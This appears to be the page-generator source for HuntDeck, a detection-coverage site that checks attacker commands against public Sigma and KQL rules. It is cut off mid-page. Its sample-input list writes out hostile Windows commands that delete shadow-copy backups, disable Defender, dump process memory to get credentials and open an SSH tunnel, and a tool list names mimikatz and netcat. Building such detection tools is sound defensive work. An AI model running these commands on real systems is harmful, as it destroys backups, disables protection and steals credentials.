import { plainTypography } from '../editorial/style.ts'
import { longDate, plural } from '../editorial/words.ts'
import { eventsFor, programOf } from '../engine/events.ts'
import { publishedFor, type Published } from '../engine/published.ts'
import type { Query } from '../pipeline/kql.ts'
import { queryFile } from './queries.ts'
import { nextRules, type Suggestion } from '../checks/rules.ts'
import { isAlerting } from '../engine/verdict.ts'
import type { Category, Level, Outcome, Rule } from '../engine/types.ts'
import type { StoredBrief } from '../pipeline/briefs.ts'
import type { Attack, Hunt, Knowledge, ProgramNote } from '../pipeline/knowledge.ts'
import { isTracked, type Behaviour, type Stats } from '../pipeline/ledger.ts'
import type { ReportRecord } from '../pipeline/store.ts'
import { markdown, type Page } from './html.ts'
import { commandRow, hunting, resultCard, ruleRow, type Saved } from './result.ts'
import { escape, icon, LABEL, MEANING, ORDER, pill, short, type Icon } from './text.ts'

export interface SiteData {
  /** KQL by Sigma rule ID. */
  queries: Record<string, Query>
  /** Microsoft's own queries that can be tested. */
  microsoft: Published[]
  briefs: StoredBrief[]
  behaviours: Behaviour[]
  tracked: Behaviour[]
  reports: ReportRecord[]
  stats: Stats
  rules: readonly Rule[]
  knowledge: Knowledge
  attack: Attack
  hunts: Record<string, Hunt>
  picks: Record<string, string>
  commit: string
  since: (b: Behaviour) => string | undefined
  programs: Map<string, ProgramEntry>
}

const number = (n: number): string => n.toLocaleString('en-US')
const link = (href: string, text: string): string =>
  (/^https?:\/\//.test(href) ? `<a href="${escape(href)}" rel="noopener">${escape(text)}</a>` : escape(text))
const SEVERITY: Record<Level, number> = { critical: 4, high: 3, medium: 2, low: 1, informational: 0 }

const heading = (title: string, lede: string, extra = ''): string => `<div class="page-head"><div><h1>${title}</h1><p class="lede">${lede}</p></div>${extra}</div>`

/** Programs a behaviour starts, seen through any shell wrapped around them. */
export function programsOf(b: Behaviour): string[] {
  if (b.artifact.kind !== 'command') return b.artifact.kind === 'script' ? ['powershell.exe'] : []
  return [...new Set(eventsFor(b.artifact).filter(event => event.category === 'process_creation')
    .map(event => programOf(event.fields.CommandLine?.[0]?.text ?? '')).filter(Boolean)
    .map(name => (b.artifact.platform === 'windows' && !/\.\w{2,4}$/.test(name) ? `${name}.exe` : name)))]
}

/** Techniques named by the rules that match. A missed command has none. */
export const techniquesOf = (b: Behaviour): string[] => [...new Set(b.verdict.hits.flatMap(rule => rule.techniques))]

const savedItem = (b: Behaviour): Saved => ({ raw: b.artifact.raw, kind: b.artifact.kind, platform: b.artifact.platform, id: b.id, ...(b.artifact.program && { program: b.artifact.program }) })

export function commandList(items: Behaviour[], reason?: (b: Behaviour) => string): string {
  return `<ul class="commands">${items.map(b => commandRow({
    ...savedItem(b), id: b.id, outcome: b.verdict.outcome, source: b.reports[0]!.sourceName, date: b.firstReported, ...(reason && { reason: reason(b) }),
  }, '{root}')).join('')}</ul>`
}

function split(items: Behaviour[]): string {
  const counts = ORDER.map(outcome => [outcome, items.filter(b => b.verdict.outcome === outcome).length] as const).filter(([, n]) => n)
  return `<div class="split" role="img" aria-label="${counts.map(([o, n]) => `${n} ${LABEL[o].toLowerCase()}`).join(', ')}">${counts.map(([o, n]) => `<i class="v-${o} w${Math.max(1, Math.round(n / items.length * 40))}"></i>`).join('')}</div>`
}

const tally = (items: Behaviour[]): string => {
  const missed = items.filter(b => b.verdict.outcome === 'silent').length
  return `${items.length} ${plural(items.length, 'command')}, ${missed ? `${missed} missed` : 'none missed'}`
}

function briefCards(briefs: StoredBrief[]): string {
  return `<ul class="rows">${briefs.map(brief => `<li><a href="{root}briefs/${brief.slug}/"><strong>${escape(brief.title)}</strong><span>${escape(brief.description)}</span></a><time class="meta" datetime="${brief.date}">${longDate(brief.date)}</time></li>`).join('')}</ul>`
}

/** The four questions, on every page that answers one. */
const modes = (current: string): string => `<nav class="modes" aria-label="What to check">${([
  ['check/', 'check', 'A command', 'Would a rule catch it?'], ['logs/', 'logs', 'My logs', 'Is something bad in here?'],
  ['my-rules/', 'own', 'My rules', 'What do they miss?'], ['logging/', 'logging', 'My logging', 'What can I even see?'],
] as [string, Icon, string, string][]).map(([href, name, title, text]) => `<a href="{root}${href}"${href === current ? ' aria-current="page"' : ''}>${icon(name)}<span><strong>${title}</strong><small>${text}</small></span></a>`).join('')}</nav>`

const checker = (rows: number, value: string): string => `<div class="checker">
<label class="visually-hidden" for="input">Commands to check</label>
<textarea id="input" rows="${rows}" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Paste a command, or a whole threat report">${escape(value)}</textarea>
<div class="checker-bar"><button id="run" type="button" class="primary">Check</button><label class="ghost file">Open a file<input type="file" id="file" accept=".txt,.md,.log,.csv,.ps1,.bat,.sh,.json,.html"></label><span class="meta" id="status" role="status">Runs in your browser. Nothing you paste is sent anywhere.</span></div>
</div>
<div class="examples"><span class="meta">Try one:</span>${EXAMPLES.map(([name, text]) => `<button type="button" class="chip" data-example="${escape(text)}">${name}</button>`).join('')}</div>`

const EXAMPLES: [string, string][] = [
  ['Delete backups', 'vssadmin.exe delete shadows /all /quiet'],
  ['Turn off Defender', 'reg add "HKLM\\System\\CurrentControlSet\\Services\\WdFilter" /v "Start" /t REG_DWORD /d "4" /f'],
  ['Steal passwords', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full'],
  ['Open a tunnel', 'ssh -N -D 1080 user1@203.0.113.51 -p 1080'],
  ['Everyday command', 'ping.exe 10.0.0.5'],
]

function home(data: SiteData): Page {
  const { stats, briefs, tracked, picks, reports, hunts, commit, knowledge, rules } = data
  const silent = new Map(tracked.filter(b => b.verdict.outcome === 'silent').map(b => [b.id, b]))
  const open = Object.entries(picks).flatMap(([id, why]) => (silent.has(id) ? [{ b: silent.get(id)!, why }] : []))
  const [sample] = open
  const other = stats.outcomes.routine + stats.outcomes.inconclusive
  const share = (n: number): string => `${Math.round(n / stats.behaviours * 100)}%`
  const bars: [Outcome, number, string][] = [
    ['fires', stats.outcomes.fires, 'would raise an alert'], ['weak', stats.outcomes.weak, 'match only a low-priority rule'],
    ['depends', stats.outcomes.depends, 'depend on missing details'], ['silent', stats.outcomes.silent, 'match nothing at all'],
  ]
  const cards: [string, Icon, string, string][] = [
    ['logs/', 'logs', 'Search my logs for attacks', 'Open a CSV or JSON export. Nothing is uploaded and nothing needs installing.'],
    ['my-rules/', 'own', 'See what my rules miss', 'Test your own KQL or Sigma rules, or see which public ones to switch on first.'],
    ['logging/', 'logging', 'Find my blind spots', 'Tick the logs you collect and see which attacks stay invisible.'],
    ['hunts/', 'hunts', 'Start a hunt', `${Object.keys(hunts).length} step-by-step hunts, each with real commands to search for.`],
    ['rules/', 'rules', 'Get KQL queries', `Search ${number(rules.length)} public rules. ${number(Object.keys(data.queries).length)} come as tested KQL for Microsoft Defender.`],
    ['behaviors/', 'library', 'Browse real attacks', `${number(stats.behaviours)} commands that attackers ran, taken from ${stats.reports} reports.`],
    ['programs/', 'tools', 'Look up a tool', 'What certutil, rundll32 or PsExec is for, and how attackers use it.'],
    ['coverage/', 'coverage', 'See the ATT&CK map', 'Which techniques public rules watch, and which have none.'],
    ['toolbox/', 'toolbox', 'Decode something', 'Unwrap an encoded command, pull out indicators or convert a timestamp.'],
  ]
  return {
    path: '', title: 'HuntDeck', script: 'check.js',
    description: `Paste a command from a threat report and see which of ${number(rules.length)} public detection rules would catch it, which would miss it, and how to hunt for it.`,
    body: `<section class="hero"><h1>Would anyone notice this attack?</h1>
<p class="lede">Paste a command an attacker used and see whether any of ${number(rules.length)} public Sigma rules, or Microsoft's own KQL, would catch it. Then try your own logs and rules. Free, no account, and nothing leaves your browser.</p>
${modes('check/')}
${checker(4, sample ? sample.b.artifact.raw : EXAMPLES[1]![1])}</section>
<section id="output" aria-live="polite">${sample ? resultCard(sample.b.artifact, sample.b.verdict, { commit, note: knowledge.program(sample.b.artifact), telemetry: knowledge.telemetry(sample.b.artifact), href: `{root}behaviors/${sample.b.id}/`, id: sample.b.id, microsoft: publishedFor(sample.b.artifact, data.microsoft) }) : ''}</section>

<section><h2>How it works</h2><ol class="steps">
<li><strong>Attackers get written up.</strong> Security companies publish what they saw during real break-ins, including the exact commands. HuntDeck reads new reports every day.</li>
<li><strong>Each command is tested.</strong> HuntDeck runs it against the logic of public Sigma rules, which many security teams use, and against Microsoft's own published KQL.</li>
<li><strong>You see the holes.</strong> If no rule matches, someone has to go and look for it. That is threat hunting.</li>
</ol></section>

<section><h2>What public Sigma rules catch today</h2>
<p>${number(stats.behaviours)} real attacker commands from ${stats.reports} reports. Choose a group to see them.</p>
<div class="stats">${bars.map(([o, n, text]) => `<a class="stat v-${o}" href="{root}behaviors/?outcome=${o}">${pill(o)}<b>${number(n)}</b><span>${text}</span><em>${share(n)}</em></a>`).join('')}</div>
<p class="meta">The other ${other} are everyday commands, or were cut short in the report.</p></section>

<section><h2>What do you want to do?</h2><div class="cards">${cards.map(([href, name, title, text]) => `<a class="card go" href="{root}${href}">${icon(name)}<strong>${title}</strong><span>${text}</span></a>`).join('')}</div></section>

<section><h2>Real attacks that no public Sigma rule catches</h2>${commandList(open.slice(0, 6).map(item => item.b), b => picks[b.id]!)}
<p><a class="more-link" href="{root}behaviors/?outcome=silent">See all ${stats.outcomes.silent} missed commands${icon('arrow')}</a></p></section>

<section class="two"><div><h2>Latest brief</h2>${briefCards(briefs.slice(0, 3))}</div><div><h2>New reports</h2>${reportRows([...reports].sort((a, b) => b.published.localeCompare(a.published)).slice(0, 4), data)}</div></section>`,
  }
}

function reportRows(reports: ReportRecord[], data: SiteData): string {
  return `<ul class="rows">${reports.map(report => `<li data-row><a href="{root}reports/${report.id}/"><strong>${escape(plainTypography(report.title))}</strong><span>${escape(report.sourceName)}. ${tally(ownCommands(report, data))}</span></a><time class="meta" datetime="${report.published}">${longDate(report.published)}</time></li>`).join('')}</ul>`
}

const byReport = new WeakMap<Behaviour[], Map<ReportRecord, Behaviour[]>>()
function ownCommands(report: ReportRecord, { tracked }: SiteData): Behaviour[] {
  let index = byReport.get(tracked)
  if (!index) {
    byReport.set(tracked, index = new Map())
    for (const b of tracked) for (const source of new Set(b.reports)) index.set(source, [...index.get(source) ?? [], b])
  }
  return index.get(report) ?? []
}

const finder = (placeholder: string): string =>
  `<label class="visually-hidden" for="filter">Filter</label><input id="filter" class="filter" type="search" placeholder="${placeholder}" autocomplete="off" hidden>`

function behaviourPage(b: Behaviour, data: SiteData): Page {
  const { verdict, artifact } = b
  const { knowledge, commit, attack } = data
  const programs = programsOf(b)
  const microsoft = publishedFor(artifact, data.microsoft)
  const others = b.related.filter(item => !microsoft.some(query => query.url === item.url))
  const techniques = techniquesOf(b)
  const since = data.since(b)
  const names = { elastic: 'Elastic', splunk: 'Splunk', hearth: 'HEARTH', microsoft: 'Microsoft KQL' }
  const label = programs.at(-1)?.replace(/\.exe$/, '') ?? { registry: 'Registry key', pipe: 'Named pipe', script: 'PowerShell', file: 'File', command: 'Command' }[artifact.kind]
  const title = `${LABEL[verdict.outcome]}: ${short(artifact.raw, 64)}`
  const facts: [string, string][] = [
    ['First reported', longDate(b.firstReported)],
    ['Seen in', `${b.reports.length} ${plural(b.reports.length, 'report')}`],
    ['Platform', { windows: 'Windows', linux: 'Linux', macos: 'macOS' }[artifact.platform]],
    ...(programs.length ? [['Program', programs.map(name => (data.programs.has(name) ? `<a href="{root}programs/${slug(name)}/">${escape(name)}</a>` : escape(name))).join(', ')] as [string, string]] : []),
    ...(techniques.length ? [['ATT&amp;CK', techniques.slice(0, 5).map(id => `<a href="{root}techniques/${id.slice(0, 5)}/" title="${escape(attack.techniques[id]?.name ?? '')}">${id}</a>`).join(', ')] as [string, string]] : []),
    ...(since ? [['Result since', longDate(since)] as [string, string]] : []),
  ]
  return {
    path: `behaviors/${b.id}/`, title,
    description: `${MEANING[verdict.outcome]} First reported by ${b.reports[0]!.sourceName} on ${longDate(b.firstReported)}.`,
    body: `<p class="crumbs"><a href="{root}behaviors/">Attack library</a> / ${escape(label)}</p>
<h1 class="visually-hidden">${escape(title)}</h1>
<div class="columns"><div>
${resultCard(artifact, verdict, { commit, note: knowledge.program(artifact), telemetry: knowledge.telemetry(artifact), full: true, kql: true, id: b.id, microsoft })}
${verdict.near.length > 1 && !verdict.hits.length ? `<details class="more"><summary>Other rules that come close</summary><ul class="rules">${verdict.near.slice(1).map(rule => ruleRow(rule, commit)).join('')}</ul></details>` : ''}
${others.length ? `<h2>Other published detections and hunts</h2><p class="meta">Found by searching for the same program and argument. HuntDeck does not test these.</p><ul class="links">${others.map(item => `<li><span class="tag">${names[item.source]}</span>${link(item.url, plainTypography(item.title))}</li>`).join('')}</ul>` : ''}
</div><aside><dl class="facts">${facts.map(([name, value]) => `<dt>${name}</dt><dd>${value}</dd>`).join('')}</dl>
<h2>Reported in</h2><ul class="links">${b.reports.map(report => `<li><a href="{root}reports/${report.id}/">${escape(plainTypography(report.title))}</a><span class="meta">${escape(report.sourceName)}, ${longDate(report.published)}</span></li>`).join('')}</ul></aside></div>`,
  }
}

function reportPage(report: ReportRecord, data: SiteData): Page {
  const tracked = ownCommands(report, data)
  const files = data.behaviours.filter(b => !isTracked(b.artifact) && b.reports.includes(report))
  const title = plainTypography(report.title)
  return {
    path: `reports/${report.id}/`, title, description: `${tracked.length} commands taken from this ${report.sourceName} report and tested against public detection rules.`,
    body: `<p class="crumbs"><a href="{root}reports/">Threat reports</a> / ${escape(report.sourceName)}</p>
<h1>${escape(title)}</h1><p class="lede">${escape(report.sourceName)}, ${longDate(report.published)}. ${link(report.url, 'Read the original report')}.</p>
${tracked.length ? `<h2>${tally(tracked)}</h2>${split(tracked)}<div class="actions">${addAll(tracked.filter(b => b.verdict.outcome === 'silent' || b.verdict.outcome === 'depends').slice(0, 20), 'Add the missed ones to my hunt list')}</div>${commandList(tracked)}` : ''}
${report.queries.length ? `<h2>Queries in the report</h2><p>Written by the publisher and available in the original.</p><ul>${report.queries.map(query => `<li>${query.language}: ${escape(plainTypography(query.title))}</li>`).join('')}</ul>` : ''}
${files.length ? `<h2>Files mentioned</h2><ul class="plain">${files.slice(0, 40).map(b => `<li><code>${escape(b.artifact.raw)}</code></li>`).join('')}</ul>` : ''}
${report.cves.length ? `<h2>Vulnerabilities mentioned</h2><p>${report.cves.slice(0, 40).map(cve => link(`https://nvd.nist.gov/vuln/detail/${cve}`, cve)).join(', ')}</p>` : ''}`,
  }
}

const addAll = (items: Behaviour[], text: string): string =>
  (items.length ? `<button type="button" class="primary" data-add="${escape(JSON.stringify(items.map(savedItem)))}">${icon('plus')}<span>${text}</span></button>` : '')

/** `curl.exe` and the Unix `curl` are different programs, so they get different pages. */
export const slug = (name: string): string => (/\.\w{2,4}$/.test(name) ? name : `${name}-unix`).toLowerCase().replace(/\.exe$/, '').replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '')

export interface ProgramEntry { name: string; note?: ProgramNote | undefined; items: Behaviour[] }

/** Programs with a note, or seen often enough to say something about. */
export function collectPrograms(tracked: Behaviour[], knowledge: Knowledge): Map<string, ProgramEntry> {
  const found = new Map<string, ProgramEntry>()
  for (const b of tracked) {
    for (const name of programsOf(b)) {
      const entry = found.get(name) ?? { name, note: knowledge.program({ ...b.artifact, program: name }), items: [] }
      entry.items.push(b)
      found.set(name, entry)
    }
  }
  const known = /^(?:adfind|cipher|find|tasklist|whoami|nmap|procdump64|nslookup|xcopy|robocopy|cloudflared|ipconfig|systeminfo|quser|ping|dsquery|sharphound|plink|gpupdate|wusa|fsutil|hostname|arp|route|netstat|sc|cmdkey|runas|diskshadow|esentutl|expand|dism|winrs|mimikatz|anydesk|nc|ncat)(?:\.exe)?$/
  return new Map([...found].filter(([name, entry]) => entry.note || (known.test(name) && entry.items.length > 1))
    .sort(([, a], [, b]) => b.items.length - a.items.length))
}

function programPages(data: SiteData): Page[] {
  const entries = [...data.programs.values()]
  return [{
    path: 'programs/', title: 'Attacker tools', script: 'filter.js', wide: true,
    description: 'The programs attackers use most, what normal use looks like and what to look for.',
    body: `${heading('Attacker tools', 'Most of these are ordinary programs that ship with the computer. The trick is telling normal use from an attack.', finder('Filter tools'))}
<div class="cards tools">${entries.map(({ name, note, items }) => `<a class="card" data-row href="{root}programs/${slug(name)}/"><strong>${escape(name)}</strong>${note ? `<span class="clamp">${escape(note.odd)}</span>` : ''}${split(items)}<em>${tally(items)}</em></a>`).join('')}</div>`,
  }, ...entries.map(({ name, note, items }): Page => {
    const rules = new Map<string, { rule: Behaviour['verdict']['hits'][number]; n: number }>()
    for (const b of items) for (const rule of b.verdict.hits) rules.set(rule.id, { rule, n: (rules.get(rule.id)?.n ?? 0) + 1 })
    const top = [...rules.values()].sort((a, b) => b.n - a.n || SEVERITY[b.rule.level] - SEVERITY[a.rule.level]).slice(0, 8)
    return {
      path: `programs/${slug(name)}/`, title: `${name}: how attackers use it`,
      description: note ? note.odd.slice(0, 155) : `${items.length} attacker commands that use ${name}.`,
      body: `<p class="crumbs"><a href="{root}programs/">Attacker tools</a> / ${escape(name)}</p>
${heading(escape(name), `Attackers ran it in ${items.length} of the commands collected here${/\.\w{2,4}$/.test(name) ? '' : ', on Linux or macOS'}.`)}${split(items)}
${note ? `<div class="card">${hunting(note, data.knowledge.telemetry(items[0]!.artifact))}<p>${link(note.ref, 'Program documentation')}</p></div>` : ''}
<h2>Commands attackers ran</h2>${commandList(items.slice(0, 40))}
${items.length > 40 ? `<p><a class="more-link" href="{root}behaviors/?q=${encodeURIComponent(name.replace(/\.exe$/, ''))}">Search all of them${icon('arrow')}</a></p>` : ''}
${top.length ? `<h2>Rules that catch it most often</h2><ul class="rules boxed">${top.map(({ rule, n }) => ruleRow(rule, data.commit, `Catches ${n} of these commands.`)).join('')}</ul>` : ''}`,
    }
  })]
}

const firstRules = ({ tracked, rules }: SiteData): Suggestion[] =>
  nextRules(tracked.map(b => ({ id: b.id, artifact: b.artifact, outcome: b.verdict.outcome, rules: b.verdict.hits.map(rule => rule.id) })), new Set(), new Set(rules.filter(isAlerting).map(rule => rule.id)), 25)

/** The commands of a hunt, and the queries that find most of them. */
function huntItems(data: SiteData, match: string): { items: Behaviour[]; queries: { id: string; n: number }[] } {
  const pattern = new RegExp(match, 'i')
  const items = data.tracked.filter(b => pattern.test(b.artifact.raw) && !['routine', 'inconclusive'].includes(b.verdict.outcome))
  const count = new Map<string, number>()
  for (const b of items) for (const rule of b.verdict.hits) if (data.queries[rule.id]) count.set(rule.id, (count.get(rule.id) ?? 0) + 1)
  return { items, queries: [...count].map(([id, n]) => ({ id, n })).sort((a, b) => b.n - a.n || a.id.localeCompare(b.id)).slice(0, 12) }
}

/** Ready-to-download sets of KQL. */
export function queryFiles(data: SiteData): { path: string; text: string }[] {
  const { queries, commit, hunts } = data
  const pick = (ids: string[]): Query[] => ids.flatMap(id => (queries[id] ? [queries[id]] : []))
  const first = firstRules(data).map(item => item.id)
  const missed = (n: number): string[] => (n ? [`${n} commands in this hunt match no public Sigma rule, so no query here finds them. The page lists them.`] : [])
  return [
    { path: 'kql/first-25.kql', text: queryFile('The 25 public rules to switch on first', pick(first), commit, first.length > pick(first).length ? [`${first.length - pick(first).length} of the ${first.length} rules have no KQL version and are left out.`] : []) },
    ...Object.entries(hunts).flatMap(([id, hunt]) => {
      const { items, queries: found } = huntItems(data, hunt.match)
      return found.length ? [{ path: `hunts/${id}/queries.kql`, text: queryFile(hunt.title, pick(found.map(item => item.id)), commit, missed(items.filter(b => b.verdict.outcome === 'silent').length)) }] : []
    }),
  ]
}

function huntPages(data: SiteData): Page[] {
  const ruleById = new Map(data.rules.map(rule => [rule.id, rule]))
  const entries = Object.entries(data.hunts).map(([id, hunt]) => {
    const { items, queries } = huntItems(data, hunt.match)
    const group = (outcome: Outcome, max: number) => {
      const used = new Map<string, number>()
      return items.filter(b => b.verdict.outcome === outcome).filter(b => {
        const key = programsOf(b).at(-1) ?? b.artifact.kind
        used.set(key, (used.get(key) ?? 0) + 1)
        return used.get(key)! <= 3
      }).slice(0, max)
    }
    // The log sources of the system most of these commands ran on.
    const on = (b: Behaviour): number => items.filter(other => other.artifact.platform === b.artifact.platform && other.artifact.kind === b.artifact.kind).length
    const usual = items.reduce<Behaviour | undefined>((best, b) => (!best || on(b) > on(best) ? b : best), undefined)
    return { id, hunt, items, usual, queries, missed: group('silent', 12), caught: [...group('depends', 3), ...group('weak', 3), ...group('fires', 8)] }
  })
  return [{
    path: 'hunts/', title: 'Ready-made hunts', wide: true, description: 'Step-by-step threat hunts built on commands from real attacks.',
    body: `${heading('Ready-made hunts', 'Each hunt is one question you can answer from your logs, with the steps and the real commands to search for. Pick one and give it an hour.')}
<div class="cards">${entries.map(({ id, hunt, items }) => `<a class="card hunt" href="{root}hunts/${id}/"><span class="tag">${escape(hunt.tactic)}</span><strong>${escape(hunt.title)}</strong><span>${escape(hunt.question)}</span>${split(items)}<em>${tally(items)}</em></a>`).join('')}</div>`,
  }, ...entries.map(({ id, hunt, items, usual, queries, missed, caught }): Page => ({
    path: `hunts/${id}/`, title: hunt.title, description: hunt.question,
    body: `<p class="crumbs"><a href="{root}hunts/">Ready-made hunts</a> / ${escape(hunt.tactic)}</p>
${heading(escape(hunt.title), escape(hunt.question))}
<div class="columns"><div>
<div class="card"><h2>Why it matters</h2><p>${escape(hunt.why)}</p><h2>Steps</h2><ol class="numbered">${hunt.steps.map(step => `<li>${escape(step)}</li>`).join('')}</ol>
<div class="actions">${addAll([...missed, ...caught].slice(0, 12), 'Add these commands to my hunt list')}${queries.length ? `<a class="ghost" href="{root}hunts/${id}/queries.kql" download>Download the KQL</a>` : ''}</div></div>
${queries.length ? `<h2>KQL to run in Microsoft Defender</h2><p>Published rules, converted to KQL. Each count is how many commands of this hunt the query finds.</p><ul class="rules boxed">${queries.slice(0, 6).map(item => ruleRow(ruleById.get(item.id)!, data.commit, `Finds ${item.n} of ${items.length}.`)).join('')}</ul>${queries.length > 6 ? `<p class="meta">The download has all ${queries.length}.</p>` : ''}` : ''}
${missed.length ? `<h2>Search for these yourself</h2><p>Attackers ran them, and no public Sigma rule finds them. Search for the text of the command.</p>${commandList(missed)}` : ''}
${caught.length ? `<h2>Check that your rules catch these</h2><p>Public rules exist. Make sure they are switched on, then see what they return.</p>${commandList(caught)}` : ''}
</div><aside><dl class="facts"><dt>Real commands</dt><dd>${items.length}</dd><dt>Missed by Sigma rules</dt><dd>${items.filter(b => b.verdict.outcome === 'silent').length}</dd><dt>Tactic</dt><dd>${escape(hunt.tactic)}</dd></dl>
${hunting(undefined, usual && data.knowledge.telemetry(usual.artifact))}</aside></div>`,
  }))]
}

function coveragePages(data: SiteData): Page[] {
  const { attack, rules, tracked, commit } = data
  const parent = (id: string): string => id.slice(0, 5)
  const ruleIndex = new Map<string, Rule[]>()
  for (const rule of rules) for (const id of new Set(rule.techniques.map(parent))) ruleIndex.set(id, [...ruleIndex.get(id) ?? [], rule])
  const seen = new Map<string, Behaviour[]>()
  for (const b of tracked) for (const id of new Set(techniquesOf(b).map(parent))) seen.set(id, [...seen.get(id) ?? [], b])
  const techniques = Object.entries(attack.techniques).filter(([id]) => !id.includes('.'))
  const heat = (n: number): number => (n === 0 ? 0 : n < 5 ? 1 : n < 20 ? 2 : n < 60 ? 3 : 4)
  const reach = techniques.filter(([id]) => ruleIndex.has(id))
  return [{
    path: 'coverage/', title: 'ATT&CK map', wide: true, description: 'How many public detection rules watch each MITRE ATT&CK technique, and which techniques real attackers used.',
    body: `${heading('ATT&amp;CK map', 'ATT&amp;CK is a public list of the things attackers do. A darker box has more public rules. A dot means a rule caught it in a real report.')}
<p class="legend-row"><span><i class="h0"></i>No rule</span><span><i class="h1"></i>1 to 4</span><span><i class="h2"></i>5 to 19</span><span><i class="h3"></i>20 to 59</span><span><i class="h4"></i>60 or more</span><span><i class="dot"></i>Seen in reports</span></p>
<div class="matrix">${attack.tactics.map(([key, name]) => {
      const column = techniques.filter(([, technique]) => technique.tactics.includes(key)).sort(([a], [b]) => (ruleIndex.get(b)?.length ?? 0) - (ruleIndex.get(a)?.length ?? 0) || a.localeCompare(b))
      return `<section><h2>${escape(name)}</h2><p class="meta">${column.filter(([id]) => ruleIndex.has(id)).length} of ${column.length} have a rule</p>${column.map(([id, technique]) => {
        const n = ruleIndex.get(id)?.length ?? 0
        const text = `${escape(technique.name)}<small>${n ? `${n} ${plural(n, 'rule')}` : 'No rule'}</small>`
        return n ? `<a class="cell h${heat(n)}${seen.has(id) ? ' seen' : ''}" href="{root}techniques/${id}/" title="${id}">${text}</a>` : `<span class="cell h0" title="${id}">${text}</span>`
      }).join('')}</section>`
    }).join('')}</div>
<p class="meta">The count covers rules for programs, scripts, files, the registry and pipes. Rules for cloud, network and identity logs are not included, so an empty box can still be covered elsewhere. Many rules do not mean good coverage. ATT&amp;CK version ${escape(attack.version)}. <a href="{root}api/navigator.json" download>Download for ATT&amp;CK Navigator</a>.</p>`,
  }, ...reach.map(([id, technique]): Page => {
    const own = ruleIndex.get(id)!.sort((a, b) => Number(a.set === 'hunting') - Number(b.set === 'hunting') || SEVERITY[b.level] - SEVERITY[a.level] || a.title.localeCompare(b.title))
    const items = seen.get(id) ?? []
    const subs = Object.entries(attack.techniques).filter(([sub]) => sub.startsWith(`${id}.`) && own.some(rule => rule.techniques.includes(sub)))
    return {
      path: `techniques/${id}/`, title: `${id} ${technique.name}`, description: `Public detection rules and real attacker commands for ATT&CK technique ${id}, ${technique.name}.`,
      body: `<p class="crumbs"><a href="{root}coverage/">ATT&amp;CK map</a> / ${attack.tactics.filter(([key]) => technique.tactics.includes(key)).map(([, name]) => escape(name)).join(', ')}</p>
${heading(`${escape(technique.name)} <small>${id}</small>`, `${own.length} public ${plural(own.length, 'rule')}. ${items.length ? `${items.length} attacker ${plural(items.length, 'command')} matched one of them.` : 'No command from the reports matched one of them.'}`)}
<p>${link(`https://attack.mitre.org/techniques/${id}/`, 'Description on attack.mitre.org')}${subs.length ? `. Includes ${subs.map(([sub, entry]) => `${escape(entry.name)} (${sub})`).join(', ')}` : ''}.</p>
${items.length ? `<h2>Attacker commands</h2>${commandList(items.slice(0, 15))}` : ''}
<h2>Rules</h2><ul class="rules boxed">${own.slice(0, 20).map(rule => ruleRow(rule, commit)).join('')}</ul>
${own.length > 20 ? `<p><a class="more-link" href="{root}rules/?technique=${id}">See all ${own.length} in the rule list${icon('arrow')}</a></p>` : ''}`,
    }
  })]
}

const select = (name: string, label: string, options: [string, string][]): string =>
  `<label><span class="visually-hidden">${label}</span><select name="${name}" aria-label="${label}"><option value="">${label}</option>${options.map(([value, text]) => `<option value="${value}">${text}</option>`).join('')}</select></label>`
const PLATFORMS: [string, string][] = [['windows', 'Windows'], ['linux', 'Linux'], ['macos', 'macOS']]

const LOGS: [Category, string, string][] = [
  ['process_creation', 'Command lines', 'Every program that starts, with its full command. The most useful log for hunting.'],
  ['ps_script', 'PowerShell scripts', 'The text of scripts, including those that were encoded or never saved to disk.'],
  ['registry', 'Registry changes', 'Writes to the Windows settings database, where attackers switch off tools and stay after a reboot.'],
  ['pipe_created', 'Named pipes', 'A Windows channel between programs. Attack frameworks often leave a recognizable name.'],
]
const LOG_NOTES: Record<string, string> = { process_creation: 'command.windows', ps_script: 'script.windows', registry: 'registry.windows', pipe_created: 'pipe.windows' }

/** How many attacks each combination of logs shows, and how many a rule would catch in it. */
export function loggingData({ tracked, rules }: SiteData): { total: number; order: string[]; groups: [number, number, number][] } {
  const order = LOGS.map(([category]) => category as string)
  const category = new Map(rules.map(rule => [rule.id, rule.category]))
  const bit = (name: string | undefined): number => { const i = order.indexOf(name ?? ''); return i < 0 ? 0 : 1 << i }
  const groups = new Map<string, number>()
  for (const b of tracked) {
    const visible = eventsFor(b.artifact).reduce((mask, event) => mask | bit(event.category), 0)
    const caught = b.verdict.hits.filter(isAlerting).reduce((mask, rule) => mask | bit(category.get(rule.id)), 0)
    groups.set(`${visible},${caught}`, (groups.get(`${visible},${caught}`) ?? 0) + 1)
  }
  return { total: tracked.length, order, groups: [...groups].map(([key, n]) => { const [visible, caught] = key.split(',').map(Number); return [visible!, caught!, n] }) }
}

function ownPages(data: SiteData): Page[] {
  const { stats, rules, commit, knowledge } = data
  const library = new Map(rules.map(rule => [rule.id, rule]))
  const start = firstRules(data)
  const example = Object.values(data.queries).find(query => /Copy From Or To Admin|Nltest\.EXE$/i.test(query.title)) ?? Object.values(data.queries)[0]
  const exampleText = example ? queryFile(example.title, [example], commit) : ''
  const covers = start.reduce((n, item) => n + item.adds, 0)
  const logging = loggingData(data)
  return [
    {
      path: 'logs/', title: 'Check my logs', script: 'logs.js',
      description: 'Open an exported log and see which commands match public detection rules or real attacks. It runs in your browser and uploads nothing.',
      body: `${heading('Check my logs', 'Open an exported log. HuntDeck tests every command in it against public detection rules and against commands from real attacks, then shows what to look at first.')}
${modes('logs/')}
<div class="checker"><label class="visually-hidden" for="input">Log lines</label><textarea id="input" rows="6" spellcheck="false" autocapitalize="off" autocomplete="off" placeholder="Drop a CSV or JSON file here, or paste log lines"></textarea>
<div class="checker-bar"><label class="primary file">Open a file<input type="file" id="file" accept=".csv,.tsv,.json,.jsonl,.ndjson,.txt,.log,.evtx"></label><button id="run" type="button" class="ghost">Check pasted text</button><button id="sample" type="button" class="ghost">Try a sample log</button>${select('platform', 'Detect system', PLATFORMS).replace('<select ', '<select id="platform" ')}</div></div>
<p class="meta private" id="status" role="status">The log stays on your computer. HuntDeck has no server to send it to.</p>
<section id="output" aria-live="polite"></section>
<section><h2>How to get a log file</h2><p>Any table with a column of command lines works. Column names from these sources are recognized.</p>
<dl class="advice card"><dt>Microsoft Defender XDR</dt><dd>In advanced hunting, open the <code>DeviceProcessEvents</code> table for the days you want and choose Export.</dd>
